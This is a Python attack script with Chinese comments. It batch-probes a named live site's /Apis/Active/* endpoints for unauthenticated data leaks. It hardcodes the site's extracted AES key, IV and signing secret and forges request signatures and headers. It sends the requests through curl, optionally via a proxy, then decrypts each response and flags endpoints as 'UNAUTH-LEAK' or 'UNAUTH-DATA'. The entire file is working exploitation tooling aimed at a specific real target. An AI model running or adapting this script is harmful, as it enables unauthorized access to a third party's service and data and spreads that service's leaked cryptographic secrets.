#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# yijingji 系 /Apis/Active/* act=init 未授权读取活动配置 —— 横向批量版
# 依赖：pycryptodome（或自动回退 node）；签名算法见知识库 #558
# 用法：python3 scan_active.py --host www.yijingji.club --port 9758 [--proxy http://ip:port] [--ep /Active/lolWorldsMatch]
import sys, json, time, hashlib, base64, subprocess, argparse, os
from urllib.parse import quote, unquote

KEY = b"s8k2f7d9a5q4w6e8r3t1y5u7i0p9l2k4"
IV  = b"9x2m7k5n8p4q6r3t"
SECRET = "YJJ_2024--"      # 前端 api-*.js 常量拼接；同族三域名一致

try:
    from Crypto.Cipher import AES
except ImportError:
    AES = None

def zero_pad(b):
    r = len(b) % 16
    return b + (b'\0' * (16 - r) if r else b)

def enc(plain):
    if AES:
        c = AES.new(KEY, AES.MODE_CBC, IV)
        return base64.b64encode(c.encrypt(zero_pad(plain.encode('utf-8')))).decode()
    return subprocess.check_output(['node', '-e', '''
const crypto=require("crypto");
const KEY=Buffer.from("s8k2f7d9a5q4w6e8r3t1y5u7i0p9l2k4"),IV=Buffer.from("9x2m7k5n8p4q6r3t");
let c=crypto.createCipheriv("aes-256-cbc",KEY,IV);c.setAutoPadding(false);
let b=Buffer.from(process.argv[1],"utf8");let p=b.length%16;if(p)b=Buffer.concat([b,Buffer.alloc(16-p)]);
process.stdout.write(Buffer.concat([c.update(b),c.final()]).toString("base64"));
''', plain.encode()]).decode()

def dec(b64):
    if AES:
        pt = AES.new(KEY, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
        return pt.rstrip(b'\0').decode('utf-8', errors='replace')
    return subprocess.check_output(['node', '-e', '''
const crypto=require("crypto");
const KEY=Buffer.from("s8k2f7d9a5q4w6e8r3t1y5u7i0p9l2k4"),IV=Buffer.from("9x2m7k5n8p4q6r3t");
let c=crypto.createDecipheriv("aes-256-cbc",KEY,IV);c.setAutoPadding(false);
let pt=Buffer.concat([c.update(Buffer.from(process.argv[1],"base64")),c.final()]);
let n=pt.length;while(n>0&&pt[n-1]===0)n--;process.stdout.write(pt.slice(0,n).toString("utf8"));
''', b64]).decode()

def Menv(o):
    # 参数按 key 排序 -> urlencode -> 再 unquote（前端 qs.stringify 后 decodeURIComponent）
    s = '&'.join('%s=%s' % (quote(k, safe="-_.!~*'()"), quote(str(o[k]), safe="-_.!~*'()"))
                 for k in sorted(o.keys()))
    return unquote(s)

def build(data):
    ts = int(time.time())
    i = dict(data); i['t'] = ts
    m = enc(Menv(i))
    i['auth_key'] = hashlib.md5((m + SECRET).encode()).hexdigest()
    pcw = hashlib.md5(("YJJ_value1" + str(ts)).encode()).hexdigest()
    return json.dumps(i), pcw

def send(base, ep, data, proxy=None, timeout=35, ua=None):
    body, pcw = build(data)
    url = base.rstrip('/') + '/Apis' + ep
    cmd = ['curl', '-sk', '--max-time', str(timeout), '-X', 'POST', url,
           '-H', 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8',
           '-H', 'User-Agent: ' + (ua or os.environ.get('ARTEX_UA', 'Mozilla/5.0')),
           '-H', 'X-Requested-With: XMLHttpRequest',
           '-H', 'Accept: application/json',
           '-H', 'PCWEBSIT: ' + pcw,
           '--data-binary', body, '-D', '-', '-w', '\n__HTTP:%{http_code}__']
    if proxy:
        cmd[1:1] = ['-x', proxy]
    p = subprocess.run(cmd, capture_output=True, timeout=timeout + 10)
    out = p.stdout.decode('utf-8', errors='replace')
    code = out.split('__HTTP:')[-1].replace('__', '').strip() if '__HTTP:' in out else '???'
    idx = out.rfind('\n__HTTP:')
    raw = out[:idx] if idx > 0 else ''
    raw = raw.split('\r\n\r\n', 1)[1] if '\r\n\r\n' in raw else raw
    plain = None
    if raw.strip():
        try:
            plain = dec(raw.strip())
        except Exception as e:
            plain = 'DECERR %s :: %s' % (e, raw[:120])
    return code, plain

ACTIVES = ["/Active/lolWorldsMatch", "/Active/nbaSeason", "/Active/IEM",
           "/Active/iemBeijing", "/Active/fissureThree", "/Active/blastSlamEight",
           "/Active/pglBucharest", "/Active/eslProS24", "/Active/sportChallenge",
           "/Active/euroFiveMatch", "/Active/findOldMember", "/Active/package"]

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--host', default='www.yijingji.club')
    ap.add_argument('--port', default='9758')
    ap.add_argument('--proxy', default=None)
    ap.add_argument('--ep', default=None, help='只测单个活动，如 /Active/lolWorldsMatch')
    ap.add_argument('--act', default='init')
    ap.add_argument('--sleep', type=float, default=2.0)
    a = ap.parse_args()
    base = 'https://%s:%s' % (a.host, a.port)
    eps = [a.ep] if a.ep else ACTIVES
    for ep in eps:
        code, plain = send(base, ep, {"act": a.act}, a.proxy)
        verdict = '?'
        try:
            j = json.loads(plain)
            if j.get('status') == 1 and isinstance(j.get('data'), (dict, list)):
                d = j['data']
                if isinstance(d, dict) and d.get('is_login') == 0:
                    verdict = 'UNAUTH-LEAK(is_login=0)'
                elif isinstance(d, dict) and d:
                    verdict = 'UNAUTH-DATA(keys=%s)' % ','.join(list(d)[:6])
                elif isinstance(d, list):
                    verdict = 'EMPTY/OK'
        except Exception:
            verdict = 'NOT-JSON'
        print('%-28s http=%s %-28s %s' % (ep, code, verdict, str(plain)[:180].replace('\n', ' ')), flush=True)
        time.sleep(a.sleep)

if __name__ == '__main__':
    main()